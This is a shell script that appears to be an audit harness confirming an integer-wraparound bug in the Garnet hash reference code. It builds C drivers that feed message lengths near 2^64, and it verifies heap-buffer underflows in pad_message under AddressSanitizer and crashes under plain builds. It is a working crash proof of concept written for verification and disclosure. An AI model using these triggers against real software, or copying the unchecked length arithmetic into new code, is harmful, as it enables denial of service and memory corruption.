#!/bin/sh
# hash-11-8: All 7 Garnet Reference C files and Additional_Implementation's
# hash_garnet_universal.c compute (msg_len_bits + 7) / 8 in 64-bit unsigned
# arithmetic, wrapping msg_len_bits in [2^64 - 7, 2^64 - 1] to 0.
#
# In Reference_Implementation, alloc_size collapses to 256 bytes so
# calloc(256, 1) succeeds (even with msg = NULL), memcpy is skipped, and
# pad_message() computes (int)(bit_len / 8 + 1) == 0 and underflows
# temp_msg[-1]. In Additional_Implementation (built with -DCRYPTHASH_GARNET_H),
# pad_message() underflows the caller's heap buffer at msg[-1].
#
# Verifies:
#   1. Under AddressSanitizer across all 7 Reference C files + Additional:
#      - msg_len_bits = 0 succeeds (rc = 0).
#      - Pre-wrap msg_len_bits = 2^64 - 8 returns rc = -1 cleanly (Reference).
#      - Wrap triggers (2^64 - 1 and 2^64 - 7, with msg = NULL for Reference)
#        hit ASan heap-buffer-overflow 1 byte before a 256-byte region in
#        pad_message.
#   2. Under plain -O2 (no ASan, stock glibc) across all 7 wrap lengths
#      2^64 - 1 .. 2^64 - 7 (with msg = NULL):
#      - Garnet-512 aborts 7/7 with SIGABRT (glibc heap corruption).
#      - Garnet-768 and Garnet-1024 crash 7/7 with SIGSEGV (u64 absorb loop).
set -eu

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "${NGCC_ROOT:-$ROOT}" || exit 2

ID=hash-11-8
CC="${CC:-gcc}"
command -v "$CC" >/dev/null 2>&1 || { echo "SKIP $ID: $CC not found"; exit 77; }

TMPDIR="${TMPDIR:-/tmp}"
WORK="$(mktemp -d "$TMPDIR/ngcc_hash11_8.XXXXXX")" || exit 2
trap 'rm -rf -- "$WORK"' EXIT HUP INT TERM

BASE="hash-11/Garnet/Implementations/API_CryptHash/Implementations"
REF="$BASE/Reference_Implementation/Garnet"
ADD="$BASE/Additional_Implementation"

for f in Garnet_512.c Garnet_512_512.c Garnet_512_640.c Garnet_512_768.c Garnet_512_896.c Garnet_768.c Garnet_1024.c; do
    grep -Fq '(msg_len_bits + 7) / 8' "$REF/$f" && grep -Fq 'msg[byte_num - 1]' "$REF/$f" ||
        { echo "NOT CONFIRMED $ID: $REF/$f differs from archive"; exit 1; }
done
grep -Fq '(msg_len_bits + 7) / 8' "$ADD/hash_garnet_universal.c" &&
    grep -Fq 'msg[byte_num - 1]' "$ADD/hash_garnet_universal.c" ||
    { echo "NOT CONFIRMED $ID: $ADD/hash_garnet_universal.c differs from archive"; exit 1; }

# Verify ASan availability
printf 'int main(void){return 0;}\n' > "$WORK/asan_probe.c"
if ! "$CC" -O1 -fsanitize=address -o "$WORK/asan_probe" "$WORK/asan_probe.c" 2>/dev/null ||
   ! ASAN_OPTIONS=detect_leaks=0 "$WORK/asan_probe" 2>/dev/null; then
    echo "SKIP $ID: AddressSanitizer unavailable"
    exit 77
fi

cat <<'EOF' > "$WORK/drv_ref.c"
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "CryptHash_Garnet.h"

int main(int argc, char **argv) {
    if (argc != 3) return 2;
    int dlen = atoi(argv[1]);
    unsigned char digest[128];
    memset(digest, 0, sizeof(digest));
    unsigned long long bits = 0;
    const unsigned char empty[1] = {0};
    const unsigned char *msg = NULL;
    if (strcmp(argv[2], "zero") == 0) {
        bits = 0ULL;
        msg = empty;
    } else if (strcmp(argv[2], "prewrap") == 0) {
        bits = 0xfffffffffffffff8ULL;
        msg = NULL;
    } else if (strcmp(argv[2], "max1") == 0) {
        bits = 0xffffffffffffffffULL;
        msg = NULL;
    } else if (strcmp(argv[2], "max7") == 0) {
        bits = 0xfffffffffffffff9ULL;
        msg = NULL;
    } else {
        return 2;
    }
    int rc = CryptHash(dlen, msg, bits, digest);
    printf("dlen=%d mode=%s rc=%d d0=%02x%02x%02x%02x\n",
           dlen, argv[2], rc, digest[0], digest[1], digest[2], digest[3]);
    return 0;
}
EOF

cat <<'EOF' > "$WORK/drv_add.c"
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

extern int CryptHash(int digest_len_bits, unsigned char *msg,
                     unsigned long long msg_len_bits, unsigned char *digest);

int main(int argc, char **argv) {
    if (argc != 2) return 2;
    unsigned char *buf = (unsigned char *)calloc(256, 1);
    unsigned char digest[128];
    if (!buf) return 2;
    memset(digest, 0, sizeof(digest));
    unsigned long long bits = (strcmp(argv[1], "zero") == 0) ? 0ULL : 0xffffffffffffffffULL;
    int rc = CryptHash(512, buf, bits, digest);
    printf("add mode=%s rc=%d d0=%02x%02x%02x%02x\n",
           argv[1], rc, digest[0], digest[1], digest[2], digest[3]);
    free(buf);
    return 0;
}
EOF

cat <<'EOF' > "$WORK/drv_plain.c"
#include <fcntl.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/wait.h>
#include <unistd.h>
#ifdef __linux__
#include <sys/prctl.h>
#endif
#include "CryptHash_Garnet.h"

int main(int argc, char **argv) {
    if (argc != 2) return 2;
    struct rlimit rl = {0, 0};
    (void)setrlimit(RLIMIT_CORE, &rl);
    int dlen = atoi(argv[1]);
    unsigned char digest[128];
    const unsigned char empty[1] = {0};

    int rc0 = CryptHash(dlen, empty, 0ULL, digest);
    int saved_err = dup(STDERR_FILENO);
    int devnull = open("/dev/null", O_WRONLY);
    if (devnull >= 0) dup2(devnull, STDERR_FILENO);
    int rc_pre = CryptHash(dlen, NULL, 0xfffffffffffffff8ULL, digest);
    if (saved_err >= 0) { dup2(saved_err, STDERR_FILENO); close(saved_err); }
    if (devnull >= 0) close(devnull);

    int sigabrt = 0, sigsegv = 0, other_sig = 0, survived = 0;
    for (unsigned long long k = 1; k <= 7; k++) {
        pid_t pid = fork();
        if (pid < 0) return 2;
        if (pid == 0) {
#ifdef __linux__
            (void)prctl(PR_SET_DUMPABLE, 0);
#endif
            if (!freopen("/dev/null", "w", stderr)) _exit(99);
            (void)CryptHash(dlen, NULL, 0ULL - k, digest);
            _exit(0);
        }
        int st = 0;
        if (waitpid(pid, &st, 0) < 0) return 2;
        if (WIFSIGNALED(st)) {
            int s = WTERMSIG(st);
            if (s == SIGABRT) sigabrt++;
            else if (s == SIGSEGV) sigsegv++;
            else other_sig++;
        } else {
            survived++;
        }
    }
    printf("plain dlen=%d rc0=%d rc_pre=%d sigabrt=%d/7 sigsegv=%d/7 other_sig=%d survived=%d\n",
           dlen, rc0, rc_pre, sigabrt, sigsegv, other_sig, survived);
    return 0;
}
EOF

ASAN_FLAGS="-O1 -g -fno-omit-frame-pointer -fsanitize=address -w"
ASAN_ENV="detect_leaks=0:symbolize=1:allocator_may_return_null=1"

check_asan_ref() {
    bin="$1"
    label="$2"
    dlen="$3"

    ASAN_OPTIONS="$ASAN_ENV" "$bin" "$dlen" zero > "$WORK/out" 2>&1 ||
        { cat "$WORK/out"; echo "NOT CONFIRMED $ID: $label zero control failed"; exit 1; }
    grep -q "dlen=$dlen mode=zero rc=0 " "$WORK/out" ||
        { cat "$WORK/out"; echo "NOT CONFIRMED $ID: $label zero control rc!=0"; exit 1; }

    ASAN_OPTIONS="$ASAN_ENV" "$bin" "$dlen" prewrap > "$WORK/out" 2>&1 ||
        { cat "$WORK/out"; echo "NOT CONFIRMED $ID: $label prewrap failed"; exit 1; }
    grep -q "dlen=$dlen mode=prewrap rc=-1 " "$WORK/out" ||
        { cat "$WORK/out"; echo "NOT CONFIRMED $ID: $label prewrap rc!=-1"; exit 1; }

    for mode in max1 max7; do
        if ASAN_OPTIONS="$ASAN_ENV" "$bin" "$dlen" "$mode" > "$WORK/out" 2>&1; then
            cat "$WORK/out"
            echo "NOT CONFIRMED $ID: $label $mode did not trigger ASan"
            exit 1
        fi
        grep -q 'ERROR: AddressSanitizer: heap-buffer-overflow' "$WORK/out" &&
            grep -q 'located 1 bytes before 256-byte region' "$WORK/out" &&
            grep -q 'in pad_message' "$WORK/out" ||
            { cat "$WORK/out"; echo "NOT CONFIRMED $ID: $label $mode ASan report mismatch"; exit 1; }
    done
    echo "ASan $label (dlen=$dlen): zero rc=0; 2^64-8 rc=-1; 2^64-1 and 2^64-7 hit heap-buffer-overflow 1B before 256B region in pad_message"
}

# Build and verify all 7 Reference C files under ASan (compile shared objects once)
"$CC" $ASAN_FLAGS -I"$REF" -c "$WORK/drv_ref.c" -o "$WORK/drv_ref.o"
"$CC" $ASAN_FLAGS -I"$REF" -c "$REF/CryptHash_Garnet.c" -o "$WORK/CryptHash_Garnet.o"
"$CC" $ASAN_FLAGS -I"$REF" -c "$REF/Garnet_768.c" -o "$WORK/Garnet_768.o"
"$CC" $ASAN_FLAGS -I"$REF" -c "$REF/Garnet_1024.c" -o "$WORK/Garnet_1024.o"

for f512 in Garnet_512.c Garnet_512_512.c Garnet_512_640.c Garnet_512_768.c Garnet_512_896.c; do
    bin="$WORK/asan_${f512%.c}"
    "$CC" $ASAN_FLAGS -I"$REF" "$WORK/drv_ref.o" "$WORK/CryptHash_Garnet.o" \
        "$REF/$f512" "$WORK/Garnet_768.o" "$WORK/Garnet_1024.o" -o "$bin"
    check_asan_ref "$bin" "$f512" 512
done
check_asan_ref "$WORK/asan_Garnet_512" "Garnet_768.c" 768
check_asan_ref "$WORK/asan_Garnet_512" "Garnet_1024.c" 1024

# Additional_Implementation: confirm shipped compile failure, then ASan with -DCRYPTHASH_GARNET_H
if "$CC" -O2 -c -o "$WORK/shipped_add.o" "$ADD/hash_garnet_universal.c" > "$WORK/add_shipped.log" 2>&1; then
    echo "note: Additional_Implementation compiled against CryptHash_Garnet.h"
else
    grep -q 'conflicting types for .CryptHash' "$WORK/add_shipped.log" ||
        { cat "$WORK/add_shipped.log"; echo "NOT CONFIRMED $ID: unexpected Additional build error"; exit 1; }
fi
"$CC" $ASAN_FLAGS -DCRYPTHASH_GARNET_H -I"$ADD" "$WORK/drv_add.c" \
    "$ADD/hash_garnet_universal.c" -o "$WORK/asan_add"
ASAN_OPTIONS="$ASAN_ENV" "$WORK/asan_add" zero > "$WORK/out" 2>&1 ||
    { cat "$WORK/out"; echo "NOT CONFIRMED $ID: Additional zero control failed"; exit 1; }
grep -q 'add mode=zero rc=0 ' "$WORK/out" ||
    { cat "$WORK/out"; echo "NOT CONFIRMED $ID: Additional zero control rc!=0"; exit 1; }
if ASAN_OPTIONS="$ASAN_ENV" "$WORK/asan_add" max1 > "$WORK/out" 2>&1; then
    cat "$WORK/out"
    echo "NOT CONFIRMED $ID: Additional max1 did not trigger ASan"
    exit 1
fi
grep -q 'ERROR: AddressSanitizer: heap-buffer-overflow' "$WORK/out" &&
    grep -q 'located 1 bytes before 256-byte region' "$WORK/out" &&
    grep -q 'in pad_message' "$WORK/out" ||
    { cat "$WORK/out"; echo "NOT CONFIRMED $ID: Additional ASan report mismatch"; exit 1; }
echo "ASan Additional_Implementation (-DCRYPTHASH_GARNET_H): zero rc=0; 2^64-1 hits heap-buffer-overflow 1B before 256B caller buffer in pad_message"

# Plain -O2 (no ASan, stock glibc) crash verification across all 7 wrap lengths
"$CC" -O2 -w -I"$REF" "$WORK/drv_plain.c" "$REF/CryptHash_Garnet.c" \
    "$REF/Garnet_512.c" "$REF/Garnet_768.c" "$REF/Garnet_1024.c" -o "$WORK/plain_ref"

for dlen in 512 768 1024; do
    line="$("$WORK/plain_ref" "$dlen")"
    echo "$line"
    case "$dlen" in
        512)
            echo "$line" | grep -q 'rc0=0 rc_pre=-1 sigabrt=7/7 sigsegv=0/7 other_sig=0 survived=0' ||
                { echo "NOT CONFIRMED $ID: plain -O2 Garnet-512 unexpected result"; exit 1; }
            ;;
        768|1024)
            echo "$line" | grep -q 'rc0=0 rc_pre=-1 sigabrt=0/7 sigsegv=7/7 other_sig=0 survived=0' ||
                { echo "NOT CONFIRMED $ID: plain -O2 Garnet-$dlen unexpected result"; exit 1; }
            ;;
    esac
done

echo "ATTACK $ID CONFIRMED: all 7 Reference C files + Additional_Implementation wrap (msg_len_bits + 7) / 8 on [2^64 - 7, 2^64 - 1], bypass calloc, and underflow msg[-1] in pad_message (ASan 8/8; plain -O2 SIGABRT 7/7 on Garnet-512 and SIGSEGV 7/7 on Garnet-768/1024)"
exit 0
